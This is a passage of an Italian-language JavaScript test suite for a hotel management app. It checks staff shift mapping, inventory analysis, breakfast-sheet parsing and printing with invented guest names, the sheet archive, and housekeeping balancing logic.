  var d = _turniSenzaEsclusi({ giorni: [{ shifts: { 'Extra Rob': 'P', 'Extra Maria': 'P', 'Extra Night': 'NC' } }] });
  ok('applicato ai turni caricati', Object.keys(d.giorni[0].shifts).sort().join(), 'Ditta Maria,Extra Night,Roberta');
})();
ok('organico HK con i nomi nuovi', DEPTS.hk.members.indexOf('Roberta') >= 0 && DEPTS.hk.members.indexOf('Anushka') >= 0 && DEPTS.hk.members.indexOf('Extra Roberta') < 0, true);

// ── Turno: "200" solo alla ditta (02/10/2026: Roberta letta con 200 il giorno del trattino) ──
sez('Turno: le camere 200 sono solo della ditta');
(function () {
  var d = _turniSenzaEsclusi({ giorni: [
    { shifts: { 'EXTRA ROB': '200', 'EXTRA': '200', 'Matarese A.': 'SOUL' } },
    { shifts: { 'EXTRA ROB': '200', 'Matarese A.': 'SOUL' } },
    { shifts: { 'EXTRA': '200', 'EXTRA ROB': 'SOUL' } }] });
  var g = d.giorni;
  ok('Roberta con 200 (letto dalla riga sotto): fuori servizio', g[0].shifts.Roberta, '-');
  ok('e la ditta resta con le sue 200', g[0].shifts.Ditta, '200');
  ok('se la riga ditta manca, le 200 tornano alla ditta', g[1].shifts.Ditta + ' / ' + g[1].shifts.Roberta, '200 / -');
  ok('un turno vero di Roberta non si tocca', g[2].shifts.Roberta, 'SOUL');
  ok('gli altri non si toccano', g[0].shifts['Matarese A.'], 'SOUL');
})();

// ── Turno: Extra ABD = Abdalla (reception), Extra BKF resta Extra BKF (colazione) — 06/10/2026 ──
sez('Turno: Abdalla e Extra BKF');
ok('Extra ABD e Abdalla diventano Abdelrahim', [_turnoNomeHK('EXTRA ABD'), _turnoNomeHK('Extra Abdalla'), _turnoNomeHK('Abdalla'), _turnoNomeHK('ABDELRAHIM A.')].join(' / '), 'Abdelrahim A. / Abdelrahim A. / Abdelrahim A. / Abdelrahim A.');
ok('Abdelrahim e\' della reception', DEPTS.fo.members.indexOf('Abdelrahim A.') >= 0 && DEPTS.hk.members.indexOf('Abdelrahim A.') < 0, true);
ok('Extra BKF resta Extra BKF, non Ditta', _turnoNomeHK('EXTRA BKF') + ' / ' + _turnoNomeHK('Extra BKF'), 'Extra BKF / Extra BKF');
ok('Extra BKF e\' della colazione', DEPTS.bkf.members.indexOf('Extra BKF') >= 0, true);
ok('le altre extra restano della ditta', _turnoNomeHK('Extra Maria'), 'Ditta Maria');

// ── Inventario: le rettifiche di stock entrano nell'analisi (06/10/2026) ──
sez('Inventario: rettifiche nell\'analisi');
(function () {
  var bm = [
    { type: 'init', qty: 10, ts: 1 },   // inventario iniziale: non conta
    { type: 'out', qty: 2, ts: 2 },     // 8
    { type: 'init', qty: 5, ts: 3 },    // rettifica: 3 spariti senza scansione
    { type: 'in', qty: 4, ts: 4 },      // 9
    { type: 'init', qty: 11, ts: 5 }];  // rettifica: 2 caricati senza registrarli
  var r = _invRettifiche(bm);
  ok('l\'inventario iniziale non e\' una rettifica', r.length, 2);
  ok('rettifica in meno = consumo non scansionato', r[0].delta, -3);
  ok('rettifica in piu\' = carico non registrato', r[1].delta, 2);
  ok('nessuna rettifica se lo stock torna', _invRettifiche([{ type: 'init', qty: 4, ts: 1 }, { type: 'out', qty: 1, ts: 2 }, { type: 'init', qty: 3, ts: 3 }]).length, 0);
})();
(function(){
  // Analisi a cicli d'ordine (25/11/2026): coppie di settimane complete, conteggi in meno inclusi.
  var G = 86400000, ora = new Date(2026, 10, 25, 12).getTime();   // mercoledì
  var lun = _invLunedi(ora).getTime();
  var bm = [{ type: 'init', qty: 100, ts: lun - 8 * 7 * G }];
  for (var w = 8; w >= 1; w--) bm.push({ type: 'out', qty: w <= 2 ? 10 : 4, ts: lun - w * 7 * G + 2 * G });
  // conteggio a metà dell'ultima settimana: mancavano 3
  var att = 100 - 6 * 4 - 2 * 10;   // stock previsto prima del conteggio (6 settimane da 4, due da 10)
  bm.push({ type: 'init', qty: att - 3, ts: lun - 7 * G + 4 * G });
  var a = _invAnalisi(bm, [{ ts: lun - 3 * 7 * G, qty: 12 }, { ts: lun - 20 * 7 * G, qty: 99 }], ora);
  ok('analisi: 4 cicli da 2 settimane', a.cicli.length, 4);
  ok('analisi: ultimo ciclo = scarichi + mancanti al conteggio', a.cicli[3], 23);
  ok('analisi: ultimo ciclo molto sopra = in aumento', a.andamento, 'su');
  ok('analisi: mancavano ai conteggi', a.mancati, 3);
  ok('analisi: ordinato solo dentro i 3 mesi', a.ordinato, 12);
  ok('analisi: senza scarti veri è stabile', _invAnalisi([{ type: 'init', qty: 50, ts: lun - 8 * 7 * G }].concat([8,7,6,5,4,3,2,1].map(function(w){ return { type: 'out', qty: 3, ts: lun - w * 7 * G + G }; })), [], ora).andamento, 'stabile');
  ok('analisi: niente decimali né giorni di autonomia', /autonomia|consumoSett|invSetPeriod/.test(String(invRenderAnalysis)), false);
  ok('catalogo e ordini: nomi e fornitori passano da _esc', /_esc\(p\.name\|\|bc\)/.test(String(invRenderCatalog)) && /_esc\(o\.fornitore/.test(String(invRenderOrders)) && /_esc\(it\.name\)/.test(String(invRenderOrders)), true);
  {
    // Breakfast Sheet dall'Upload Center (26/11/2026): Report pasti letto senza AI, 8 righe da oggi+2.
    const L = ['Soul Art Hotel', 'Totali: No colazione: 33 (28 a + 5 b), Colazioni: 542 (528 a + 14 b)',
      'Data No colazione Colazione Pranzo Cena',
      'Gio 26/11/2026 4 (4 a + 0 b) 30 (30 a + 0 b) 0 0',
      'Ven 27/11/2026 6 (6 a + 0 b) 31 (31 a + 0 b) 0 0',
      'Sab 28/11/2026 2 (2 a + 0 b) 33 (33 a + 0 b) 0 0', 'Dom 29/11/2026 11 (9 a + 2 b) 41 (41 a + 0 b) 0 0',
      'Lun 30/11/2026 5 (5 a + 0 b) 25 (25 a + 0 b) 0 0', 'Mar 01/12/2026 3 (3 a + 0 b) 19 (19 a + 0 b) 0 0',
      'Mer 02/12/2026 1 (1 a + 0 b) 29 (29 a + 0 b) 0 0', 'Gio 03/12/2026 0 38 (38 a + 0 b) 0 0',
      'Ven 04/12/2026 2 (2 a + 0 b) 38 (38 a + 0 b) 0 0', 'Sab 05/12/2026 0 55 (55 a + 0 b) 0 0',
      'Dom 06/12/2026 3 (2 a + 1 b) 65 (64 a + 1 b) 0 0'];
    const r = _bsheetRighe(L, '2026-11-26');
    ok('report pasti: 8 righe dal 28/11 al 05/12', r.righe.length + ' ' + r.righe[0].d + ' … ' + r.righe[7].d, '8 Sab 28/11 … Sab 05/12');
    ok('report pasti: RO e BB esatti (29/11: 11 RO, 41 BB)', r.righe[1].r + '/' + r.righe[1].b, '11/41');
    ok('report pasti: «0» senza parentesi', r.righe[5].r + '/' + r.righe[5].b, '0/38');
    ok('report pasti: gruppi «-» come nel foglio', r.righe[0].pg, '-');
    ok('report pasti: la riga dei totali non è un giorno', r.tutti, 11);
    ok('report pasti: PDF che parte tardi si segnala', _bsheetRighe(L.slice(6), '2026-11-26').primo, '2026-11-29');
    ok('report pasti: niente giorni utili', _bsheetRighe(L.slice(0, 5), '2026-11-26').righe.length, 0);
    ok('report pasti: l\'invio riuscito si segna (Galleria)', /_bsheetSegna\('ar'\)/.test(String(bkfSheetARSync)), true);
  }
  {
    // Foglio colazioni di domani (27/12/2026): nomi inventati.
    const P = (camera, ospite, arrivo, partenza, pax, tratt, origine, struttura) => ({ camera, ospite, arrivo, partenza, pax, tratt, origine, struttura });
    const L = [P('201', 'ROSSI ANNA', '2026-12-27', '2026-12-29', 2, 'BB', 'Booking.com', 'BH'),
      P('Art 02', 'DE PROVA LUCA', '2026-12-25', '2026-12-28', 3, 'RO', 'Sito', 'SA'),
      P('Art 3', 'VERDI UGO', '2026-12-28', '2026-12-30', 2, 'BB', 'Sito', 'SA'),
      P('Art 4', 'NERI EVA', '2026-12-25', '2026-12-27', 2, 'BB', 'Sito', 'SA'),
      P('AS Suite', 'GALLO IVO', '2026-12-26', '2026-12-29', 2, 'BB', 'Sito', 'SA'),
      P('201', 'BLU PIA', '2026-12-26', '2026-12-28', 1, 'BB', 'Sito', 'BH'),
      P('Capri', 'FUORI UNO', '2026-12-26', '2026-12-29', 2, 'BB', 'Sito', 'PR')];
    const r = _bfoRighe(L, '2026-12-27'), c = n => r.righe.find(x => x.camera === n), v = n => { const p = c(n).pms; return p ? [p.ospiti, p.out, p.nome, p.booking, p.bb].join('|') : 'libera'; };
    ok('foglio di domani: il giorno è domani, anche a fine anno', r.giorno + ' ' + _bfoDomani('2026-12-31'), '2026-12-28 2027-01-01');
    ok('foglio di domani: 32 camere nell\'ordine del foglio', r.righe.length + ' ' + r.righe[0].camera + ' ' + r.righe[10].camera + ' ' + r.righe[31].camera, '32 201 ART 1 ART 22');
    ok('foglio di domani: chi arriva oggi c\'è', v('201'), '2|29/12|ROSSI|SI|2');
    ok('foglio di domani: chi parte domani c\'è, RO = 0 BB', v('ART 2'), '3|28/12|DE PROVA|NO|0');
    ok('foglio di domani: chi arriva domani o parte oggi no', v('ART 3') + ' ' + v('ART 4'), 'libera libera');
    ok('foglio di domani: senza camera e doppioni si dicono, le altre strutture no', r.avvisi.length + ' ' + /GALLO/.test(r.avvisi[0]) + ' ' + /BLU/.test(r.avvisi[1]), '2 true true');
    ok('foglio di domani: cognomi semplici, doppi, con particella e con apostrofo',
      ['ROSSI ANNA', 'VERDI BLU JOAN', 'DE PROVA LUCA', 'DE LA PROVA ANA', "D'ESEMPIO UGO", "D' ESEMPIO UGO", 'D ESEMPIO UGO', 'D’ESEMPIO UGO', 'PROVA DE BLU ANA', 'NERI', ''].map(_bfoCognome).join('|'),
      "ROSSI|VERDI BLU|DE PROVA|DE LA PROVA|D'ESEMPIO|D'ESEMPIO|D'ESEMPIO|D'ESEMPIO|PROVA DE BLU|NERI|");
    const corr = { '201': { di: 'ROSSI', v: { bb: '1' } }, 'ART 2': { di: 'ALTRO', v: { bb: '3' } } };
    const t = _bfoTotali(r.righe, corr, '4');
    ok('foglio di domani: la correzione vale solo per lo stesso ospite', [t.ospiti, t.bb, t.ro, t.noIta].join(), '5,1,4,1');
    ok('foglio di domani: senza ITA niente NO ITA', _bfoTotali(r.righe, {}, '').noIta, null);
    ok('foglio di domani: più italiani che ospiti non è un numero buono', _bfoTotali(r.righe, {}, '9').noIta, null);
    const ora = new Date(2026, 11, 27, 16, 0);
    ok('foglio di domani: si segnala il caricamento di ieri, non quello di oggi a qualunque ora', [new Date(2026, 11, 27, 9, 0), new Date(2026, 11, 26, 18, 0), new Date(2026, 11, 27, 15, 0)].map(d => !!_bfoFreschezza(d.getTime(), ora)).join(), 'false,true,false');
    ok('foglio di domani: tutte le camere in una tabella sola, non due affiancate', /tab\(0,_bfo\.righe\.length\)/.test(String(_bfoRender)) && !/tab\(16/.test(String(_bfoRender)), true);
    const G = (a, p, pax, tratt, struttura) => ({ arrivo: '2026-12-' + a, partenza: p, pax, tratt, struttura, ospite: 'PROVA', camera: 'Art 1' });
    // dal 27/12 al 3/1: soggiorni a cavallo d'anno, un RO SoulArt, un RO di un'altra struttura, un arrivo del 2/1
    const GP = [G('27', '2026-12-30', 2, 'BB', 'SA'), G('28', '2027-01-03', 3, 'BB', 'PR'), G('29', '2026-12-31', 2, 'RO', 'BH'), G('29', '2026-12-31', 4, 'RO', 'MS'), Object.assign(G('30', '2027-01-05', 1, 'BB', 'SA'), { arrivo: '2027-01-02' })];
    const pv = _bfoPrevisione(GP, '2026-12-27');
    ok('stampa del foglio: 6 giorni da dopodomani dalle Prenotazioni, a cavallo d\'anno', pv.righe.map(x => x.d + ' ' + x.ro + '+' + x.bb).join() + ' ' + [pv.mancano, pv.ro, pv.bb, pv.mediaBb].join(), 'Mar 29/12 0+5,Mer 30/12 2+5,Gio 31/12 2+3,Ven 01/01 0+3,Sab 02/01 0+3,Dom 03/01 0+4 0,4,23,4');
    const GR = [{ nome: 'Prova Tour', arrivo: '2026-12-29', partenza: '2026-12-31', pax: 25 }, { nome: 'Esterni', arrivo: '2026-12-31', partenza: '2026-12-31', pax: 10 }];
    ok('stampa del foglio: gruppi dal mattino dopo l\'arrivo alla partenza; stesso giorno = solo colazione',
      _bfoPrevisione(GP, '2026-12-27', GR).righe.slice(0, 5).map(x => x.pg).join('|'), '-|Prova Tour 25|Prova Tour 25 + Esterni 10|-|-');
    ok('stampa del foglio: più di due gruppi si sommano', _bfoGruppi(GR.concat({ nome: 'Terzo', data: '2026-12-31', pax: 5 }), '2026-12-31'), '3 gruppi, 40 pers.');
    ok('stampa del foglio: oltre le date del PDF il giorno resta vuoto, non un numero basso', (x => x.righe.map(y => y.bb).join() + ' ' + x.mancano)(_bfoPrevisione(GP.slice(0, 4), '2026-12-27')) + ' ' + _bfoPrevisione([], '2026-12-27').mancano, '5,5,,,, 4 6');
    const F = { giorno: r.giorno, righe: r.righe, corr: { '201': { di: 'ROSSI', v: { bb: '1', nome: '<b>X' } } }, ita: '4', avvisi: [] }, H = _bfoStampaHtml(F, pv);
    ok('stampa del foglio: titolo di domani e previsione con l\'anno giusto', /BOUTIQUE HOTEL 28\/12\/26/.test(H) + ' ' + /dal 29\/12\/2026/.test(H), 'true true');
    ok('stampa del foglio: il 30/12 la previsione parte dal nuovo anno', /dal 01\/01\/2027/.test(_bfoStampaHtml({ giorno: '2026-12-31', righe: r.righe, corr: {}, ita: '' }, _bfoPrevisione([], '2026-12-30'))), true);
    ok('stampa del foglio: 32 righe, con le correzioni e senza HTML estraneo', (H.match(/<tr><td>(ART )?\d+<\/td><td>[A-Z]+<\/td>/g) || []).length + ' ' + /&lt;b&gt;X<\/td><td>SI<\/td><td>1</.test(H) + ' ' + /<b>X/.test(H), '32 true false');
    const GF = _bfoGrafico([{ d: 'Mar 29/12', bb: 50 }, { d: 'Mer 30/12', bb: 0 }, { d: 'Gio 31/12', bb: null }, { d: 'Ven 01/01', bb: 20 }]);
    ok('grafico BB: il giorno che manca interrompe la linea e ha il trattino, non zero', (GF.match(/class="lin"/g) || []).length + ' ' + (GF.match(/font-size="15"[^>]*>[^<]*/g) || []).map(x => x.split('>')[1]).join(), '2 50,0,–,20');
    const SA = new Date(2026, 11, 27, 16, 0), SO = (g, h) => new Date(2026, 11, g, h, 5).getTime(), SM = (...a) => _bfoSemaforo(...a, SA).map(x => x.ok ? 'V' : 'R').join('');
    ok('semaforo del foglio: verde solo con i dati giusti per domani', [SM(SO(27, 15), 0, 3), SM(SO(27, 9), 0, 3), SM(SO(26, 18), 0, null), SM(SO(27, 15), 2, 0)].join(), 'VVV,VVV,RVR,VRV');
    ok('semaforo del foglio: il motivo è scritto', /alle 09:05/.test(_bfoSemaforo(SO(27, 9), 2, 1, SA)[0].t) + ' ' + _bfoSemaforo(SO(27, 9), 2, 1, SA)[1].t, 'true mancano 2 giorni su 6');
    ok('dopo un caricamento vale il file più recente, non quello che il cloud dà in ritardo', /\(\+q\.ts\|\|0\)>\(\+v\.ts\|\|0\)\)\?q:v/.test(String(_prenLeggiUltimo)), true);
    ok('stampa del foglio: tutto a posto, nessuna domanda', _bfoPrimaDiStampare(F, pv).length, 0);
    ok('stampa del foglio: ITA mancante e previsione corta si dicono', _bfoPrimaDiStampare(Object.assign({}, F, { ita: '' }), _bfoPrevisione([], '2026-12-27')).length, 2);
    ok('stampa del foglio: il titolo dice i giorni veri, 6 oggi e 8 nei fogli vecchi', /a 6 giorni dal/.test(H) && /a 8 giorni dal/.test(_bfoStampaHtml(F, Object.assign({}, pv, { righe: pv.righe.concat(pv.righe.slice(0, 2)) }))), true);
    const FT = _bfoFoto(F, pv, 5), FD = _bfoDaFoto(r.giorno, JSON.parse(JSON.stringify(FT)));
    ok('archivio fogli: la ristampa è identica alla stampa, correzioni comprese', _bfoStampaHtml(FD, JSON.parse(JSON.stringify(FT.prev))) === H, true);
    const FU = _bfoArchFondi({ '2026-12-27': { ts: 1 }, '2026-12-28': { ts: 9 }, '2026-12-29': { ts: 2 } }, { '2026-12-28': { ts: 5 }, '2026-12-29': { ts: 7 } });
    ok('archivio fogli: gli altri giorni restano e vince la stampa più recente', Object.keys(FU).sort().map(k => FU[k].ts).join(), '1,9,7');
    // Foglio già stampato da correggere (31/12/2026): last minute, uscita, cambio camera, correzione a mano.
    {
      const R1 = (camera, nome, ospiti, out) => ({ camera, tipo: 'DELUXE', pms: nome ? { ospiti, out, nome, booking: 'NO', bb: ospiti } : null });
      const ST = { ita: '2', righe: [['201', 'S', '2', '29/12', 'ROSSI', 'NO', '2'], ['203', 'S', '1', '28/12', 'VERDI', 'NO', '1'], ['204', 'S', '2', '30/12', 'BLU', 'NO', '2'], ['205', 'S', '', '', '', '', ''], ['206', 'S', '', '', '', '', '']] };
      const NU = [R1('201', 'ROSSI', '2', '29/12'), R1('203'), R1('204'), R1('205', 'BLU', '2', '30/12'), R1('206', 'LAST', '2', '28/12')];
      const K = _bfoConfronta(NU, {}, ST), T = _bfoTotali(NU, K.corr, '');
      ok('foglio corretto: la last minute entra, chi è uscito resta, chi ha cambiato camera non si conta due volte', T.ospiti + ' ' + Object.keys(K.corr).join() + ' ' + K.avvisi.length + ' ' + K.cambiato, '7 203 2 true');
      ok('foglio corretto: le differenze dal foglio stampato si dicono', NU.map(x => _bfoDiverso(_bfoValori(x, K.corr), K.stampato, x.camera).slice(0, 8)).join('|'), '||stampato|non era |non era ');
      ok('foglio corretto: niente di cambiato, niente da segnalare', (k => k.cambiato + ' ' + k.avvisi.length)(_bfoConfronta([R1('201', 'ROSSI', '2', '29/12')], {}, { ita: '', righe: ST.righe.slice(0, 1) })), 'false 0');
      ok('foglio corretto: il foglio di oggi si calcola con la regola di domani', _bfoRighe(L, _bfoIeri('2026-12-28')).giorno + ' ' + _bfoIeri('2027-01-01'), '2026-12-28 2026-12-31');
      ok('foglio corretto: le correzioni di prima si leggono ancora, giorno per giorno', JSON.stringify([_bfoGiorniSalvati('{"giorno":"2026-12-28","ita":"3","corr":{}}'), _bfoGiorniSalvati('{"giorni":{"a":1}}'), _bfoGiorniSalvati('rotto')]), '[{"2026-12-28":{"ita":"3","corr":{}}},{"a":1},{}]');
      ok('foglio corretto: niente interruttore Oggi/Domani, e dopo il salvataggio si torna a domani', !/bia5-seg/.test(String(_bfoRender)) && /Stai correggendo il foglio/.test(String(_bfoRender)) && /if\(_bfo===f\)bfoVai\(''\)/.test(String(_bfoChiudi)), true);
      ok('foglio corretto: un cloud in ritardo non fa perdere il foglio appena scritto', /_bfoArchFondi\(.*_bfoDelMese\(_bfoScritti,mese\)\)/.test(String(_bfoArchLeggi)) && /Object\.assign\(_bfoScritti,miei\)/.test(String(_bfoArchInvia)), true);
    }
    ok('archivio fogli: se il cloud non risponde non si scrive', /if\(!cloud\|\|!await kvSet/.test(String(_bfoArchInvia)) && /if\(!r\.ok\)return null/.test(String(_bfoArchLeggi)), true);
    ok('archivio fogli: si tengono 12 mesi oltre a quello in corso', _bfoMesiScaduti('2026-12-27').filter((x, i) => i === 0 || i === 11).join() + ' ' + _bfoMesiScaduti('2027-01-31')[0], '2025-11,2024-12 2025-12');
    const _pr = n => [leggi('app.js'), leggi('breakfast.html')].map(t => { const a = t.indexOf('\nfunction ' + n + '('); if (a < 0) return ''; const r = t.slice(a + 1, t.indexOf('\n', a + 1)); return /\}$/.test(r) ? r : t.slice(a + 1, t.indexOf('\n}\n', a) + 2); });
    ok('app Breakfast: il foglio è disegnato dalle stesse funzioni di Compass', ['_esc', '_bfoValori', '_bfoTotali', '_bfoDaFoto', '_bfoGrafico', '_bfoStampaHtml'].filter(n => { const c = _pr(n); return c[0].length < 60 || c[0] !== c[1]; }).join(), '');
    const _ap = leggi('breakfast.html'), _fg = _ap.slice(_ap.indexOf('// ── Foglio colazioni: sola consultazione'), _ap.indexOf('// ── TAB SWITCHING'));
    ok('app Breakfast: il foglio si legge e basta', _fg.length > 2000 && !/kv\/set|kv\/delete|qmKvSet|<input|<textarea|contenteditable/i.test(_fg) && /iframe sandbox=""/.test(_fg), true);
    const _at = new Function('_bkIso', _fg.slice(_fg.indexOf('function _fgAtteso'), _fg.indexOf('// Si rilegge il cloud solo')) + 'return _fgAtteso;')(_bsheetIso);
    ok('app Breakfast: «Nuovo foglio caricato» fino alle 7:00 del giorno del foglio, anche a Capodanno', [_at(new Date(2026, 11, 30, 16, 0)), _at(new Date(2026, 11, 31, 6, 59)), _at(new Date(2026, 11, 31, 7, 0))].join(), '2026-12-31,2026-12-31,2027-01-01');
    ok('app Breakfast, Ordini: costo per coperto accanto ai coperti, solo con spesa e coperti', /\$\{copertiMon\?`[^]*\$\{totale>0\?`[^]*Costo per coperto[^]*circa[^]*ddtBkfFmt\(totale\/copertiMon\)[^]*DDT_BKF\)\.filter/.test(_ap), true);
    ok('app Breakfast: niente emoji a schermo, solo icone bkIco esistenti', (function () {
      var t = _ap.split('\n').filter(function (l) { return !/^\s*\{id:'\w+',\s*label:/.test(l); }).join('\n');   // nelle categorie l'emoji si toglie prima di mostrarle
      var nomi = (t.match(/bkIco\('(\w+)'\)/g) || []).map(function (x) { return x.slice(7, -2); }), f = t.slice(t.indexOf('function bkIco('), t.indexOf('</svg>\';\n}'));
      return (/[\u231A-\u23FF\u2600-\u26FF\u2705\u270F\u274C\uD83C-\uD83E]/.test(t) ? 'emoji ' : '') + (nomi.length > 15) + nomi.filter(function (n) { return f.indexOf('\n    ' + n + ":'") < 0; }).join();
    })(), 'true');
    ok('app Breakfast, Analisi: il confronto va sotto la percentuale e può andare a capo', (function () { var v = _ap.slice(_ap.indexOf('const _varLine='), _ap.indexOf('const _spesaPrimiGG=')); return /%<span class="an-vs">vs /.test(v) && !/nowrap/.test(v) && /\.an-vs\{display:block;/.test(_ap); })(), true);
    ok('app Breakfast: barra in basso con quattro icone SVG in stile Compass, niente emoji', (function () { var n = _ap.slice(_ap.indexOf('<nav class="bottom-nav">'), _ap.indexOf('</nav>')); return (n.match(/<span><svg /g) || []).length + ' ' + (n.match(/<span>[^<]/g) || []).length; })(), '4 0');
    ok('app Breakfast: «Nuovo foglio caricato», lampeggia la scritta e l\'icona sta ferma', /id="bnv-foglio"[^]{0,480}<em class="fg-nuovo-t">Nuovo foglio<br>caricato<\/em>/.test(_ap) && !/\.fg-nuovo-t\{[^}]*position:/.test(_ap) && /getElementById\('bnv-foglio'\)\.classList\.toggle\('fg-nuovo',c\(\)\)/.test(_fg) && /\.fg-nuovo-t\{[^}]*animation:fgNuovoLampo/.test(_ap) && !/\.fg-nuovo span\{[^}]*animation:fgNuovoLampo/.test(_ap), true);
    const _sc = new Function(_fg.slice(_fg.indexOf('function _fgScegli'), _fg.indexOf('async function fgApri')) + 'return _fgScegli;')();
    ok('app Breakfast: la mattina il foglio di oggi, dal pomeriggio quello di domani', [_sc(['2026-12-27', '2026-12-28'], '2026-12-27', 8), _sc(['2026-12-27', '2026-12-28'], '2026-12-27', 16), _sc(['2026-12-26'], '2026-12-27', 8), _sc([], '2026-12-27', 8)].join(), '2026-12-27,2026-12-28,2026-12-26,');
    ok('archivio fogli: entra nel backup di riserva', qmBackupChiavi(1).filter(k => /^qm_bkf_fogli_\d{4}-\d{2}$/.test(k)).length, 14);
    const NR = [{ camera: '201', intero: 'ROSSI MARCO', pms: { ospiti: '3', nome: 'ROSSI' } }, { camera: '203', intero: 'SMITH ANN', pms: { ospiti: '2', nome: 'SMITH' } }, { camera: '204', intero: '', pms: null }];
    const NZ = { 'ROSSI MARCO': { v: 'I' }, 'SMITH ANN': { v: 'N' }, 'VERDI': { v: 'I' } };
    ok('ITA dai nomi: somma gli ospiti delle camere italiane, NO ITA è la differenza', _bfoItaDaiNomi(NR, {}, NZ) + ' ' + _bfoTotali(NR, {}, String(_bfoItaDaiNomi(NR, {}, NZ))).noIta, '3 2');
    ok('ITA dai nomi: un nome senza risposta lascia il numero vuoto', _bfoItaDaiNomi(NR, {}, { 'ROSSI MARCO': { v: 'I' } }), null);
    ok('ITA dai nomi: ospite cambiato a mano, conta il nome nuovo', _bfoItaDaiNomi(NR, { '203': { di: 'SMITH', v: { nome: 'VERDI' } } }, NZ), 5);
    ok('ITA dai nomi: la risposta vale solo se torna nome per nome', [_bfoNazRisposta('["I","N?"]', ['A', 'B']).B.d, _bfoNazRisposta('["I"]', ['A', 'B']), _bfoNazRisposta('["I","forse"]', ['A', 'B']), _bfoNazRisposta('non so', ['A'])].join(), 'true,,,');
    ok('ITA dai nomi: all\'AI vanno solo i nomi', /righe\.map\(r=>_bfoNazNome\(r,_bfo\.corr\)\)/.test(String(_bfoNazCerca)) && /JSON\.stringify\(nomi\);/.test(String(_bfoNazChiedi)) && !/camera|partenza|_bfo\b/.test(String(_bfoNazChiedi)), true);
    ok('ITA dai nomi: parte da solo all\'apertura', /_bfoNazCerca\(\)/.test(String(bfoApri)), true);
    ok('foglio di domani: nomi scritti nella pagina passano da _esc', /_esc\(v\[k\]\)/.test(String(_bfoRender)), true);
  }
  // Operativa HKP nello stile di Compass (26/11/2026): simboli a pastiglia, gruppi come righe di titolo.
  ok('HKP: i simboli restano i disegni di sempre (QM: niente pastiglie)', ['RP', 'ND', 'LIB', 'NE'].map(c => /<img[^>]+img\/(hkp-ripasso|hkp-nd|open-sign|non-eseguito)\./.test(_hkpNSimbolo(c))).join(), 'true,true,true,true');
  ok('Applicazioni: «Da guardare» conta le nove app, nell\'ordine della tabella', MS_APPS.map(a => a.k).join(), 'bkf,cm,hk,hkb,bg,hkg,rc,dvr,inv');
  ok('Applicazioni: lo stato si legge dal pallino del riquadro', /miniapp-st-p/.test(String(_miniappStatusHTML)) && /--red/.test(String(_msLeggiStato)) && /ms-ops-amber/.test(String(_msLeggiStato)), true);
  ok('HKP: una sigla non è un simbolo', _hkpNSimbolo('AM'), '');
  ok('HKP: la casella mostra il disegno del simbolo', /_hkpNSimbolo\(v\)/.test(String(_hkpNUpdateCellDisplay)), true);
  ok('HKP: riga di titolo del gruppo in TUTTE E DUE le tabelle (altezze allineate per posizione)', (String(hkpNRenderGrid).match(/if\(row\.isFirst\)[LR]\+='<tr class="hkx-banda">/g) || []).length, 2);
  ok('senza soglia: scarso se non basta per una distribuzione', _invScarso(2, 10, 0), true);
  ok('senza soglia: basta per una distribuzione', _invScarso(5, 10, 0), false);
  ok('senza soglia: con un ordine in arrivo non è scarso', _invScarso(0, 10, 6), false);
  ok('senza soglia: senza storico non si giudica', _invScarso(0, null, 0), false);
  ok('soglia tolta da modifica, nuovo prodotto e stampa', /Soglia/.test(String(invEditProduct) + String(invAddProduct) + String(invPrintStock)), false);
  ok('Pannello di Controllo: scorte con lo stesso criterio della Stock', /_invScarsi\(wh,catalog,moves\)/.test(String(miniappInvStatus)), true);
  ok('ordini: in attesa prima dei ricevuti', /\['ordinato','In attesa'\],\['ricevuto','Ricevuti'\]/.test(String(invRenderOrders)), true);
  ok('ordini: «Crea l\'ordine» della Stock si apre ancora', /_invOrdineDaStock\)\{const x=_invOrdineDaStock;_invOrdineDaStock=null;_invApriOrdineDaStock\(x\)/.test(String(invRenderOrders)), true);
})();

// ── San Liborio con la SoulArt nel riquadro Housekeeping dell'Overview (06/10/2026) ──
sez('Overview Housekeeping: San Liborio con la SoulArt');
ok('San Liborio unito alla SoulArt, il Boutique da solo', /renderHotel\('SoulArt - San Liborio',sMerged\)/.test(String(renderPianoGiorno)) && /renderHotel\('Boutique',giorno\.boutique/.test(String(renderPianoGiorno)), true);

// ── Totale settimana e grafico: San Liborio fra le Altre, come nell'app (06/10/2026) ──
sez('Bilanciamento: San Liborio nei totali della settimana');
(function () {
  var x = _hkSplitConLiborio({ soulart: { partenze: ['Art 5', 'Art 14'], fermate: [], cambi: [] }, liborio: { partenze: ['Liborio'], fermate: [], cambi: [] } });
  ok('San Liborio va con le Altre', x.a.partenze.join() + ' / ' + x.m.partenze.join(), 'Art 14,Liborio / Art 5');
})();
// Dal 29/11/2026 il Totale settimana è per persona (dalle sigle): resta il grafico, sul Piano.
ok('il grafico lo usa', /_hkSplitConLiborio\(g\)/.test(String(renderHkWeekChart)), true);

// ─────────────────────────────────────────────────────────────────────────────
sez('Bilanciamento: giorno per giorno solo mosse che aiutano quel giorno');
// 28/10/2026. Con Gio 29/10 a 1-4 il pannello elencava due scambi in blocco "non tocca
// Gio 29/10 — cambia solo il carico" di martedi', e nessuna parola sul perche' giovedi'
// restava 1-4: le sue partenze erano tutte di ospiti gia' in casa. "Cosi' mi fai perdere
// solo tempo." Ora giorno per giorno escono solo le mosse che migliorano quel giorno, e un
// giorno bloccato dagli ospiti in casa lo dice in una frase.
(function () {
  var _piano = pianoData, _nav = pianoNavIdx;
  function giorni(base) {
    return [0, 1, 2, 3, 4, 5, 6].map(function (i) {
      var d = new Date(base); d.setDate(base.getDate() + i);
      return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
               soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] },
               boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
               liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
    });
  }
  var CHIAVE = { F: 'fermate', P: 'partenze', C: 'cambi', A: 'arrivi' };
  function riempi(G, CELLE) {
    Object.keys(CELLE).forEach(function (r) {
      CELLE[r].forEach(function (c, i) { if (CHIAVE[c]) G[i].soulart[CHIAVE[c]].push(r); });
    });
  }
  // 1) Piano del 2027: nessun giorno e' oggi. Lo scambio in blocco Art 12 ⇄ Art 14 esiste
  //    sulla settimana, ma non migliora tutti i giorni.
  var G = giorni(new Date(2027, 8, 3, 12));
  riempi(G, { 'Art 12': ['F', 'P', '.', '.', '.', 'A', 'F'],
              'Art 14': ['F', 'F', 'C', 'C', 'P', '.', 'A'],
              'Art 16': ['F', 'F', 'C', 'C', 'F', 'F', 'F'] });
